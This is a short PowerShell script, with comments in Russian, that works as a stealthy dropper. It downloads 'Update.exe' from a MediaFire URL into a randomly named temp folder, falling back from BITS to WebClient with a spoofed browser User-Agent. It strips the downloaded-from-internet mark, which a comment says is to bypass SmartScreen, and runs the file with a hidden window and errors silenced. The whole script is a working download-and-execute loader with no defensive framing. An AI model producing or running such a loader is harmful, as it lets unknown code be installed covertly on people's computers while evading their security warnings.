`# Скрываем окно консоли (если запущено через powershell.exe, а не pwsh)
# Для полного скрытия лучше запускать через wscript / -WindowStyle Hidden

$ErrorActionPreference = 'SilentlyContinue'

$url       = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# 1. Создаём временную папку
New-Item -ItemType Directory -Path $tempDir -Force | Out-Null

# 2. Фоновое скачивание через BITS (не блокирует, работает в фоне, устойчиво к обрывам)
try {
    Start-BitsTransfer -Source $url -Destination $destFile -Priority Low
}
catch {
    # Fallback — WebClient, если BITS недоступен
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent','Mozilla/5.0')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
}

# 3. Проверка и запуск
if (Test-Path $destFile) {
    # Снимаем метку "скачано из интернета" (иначе SmartScreen/Zone.Identifier)
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue

    # Запуск без окна
    Start-Process -FilePath $destFile -WindowStyle Hidden
}`
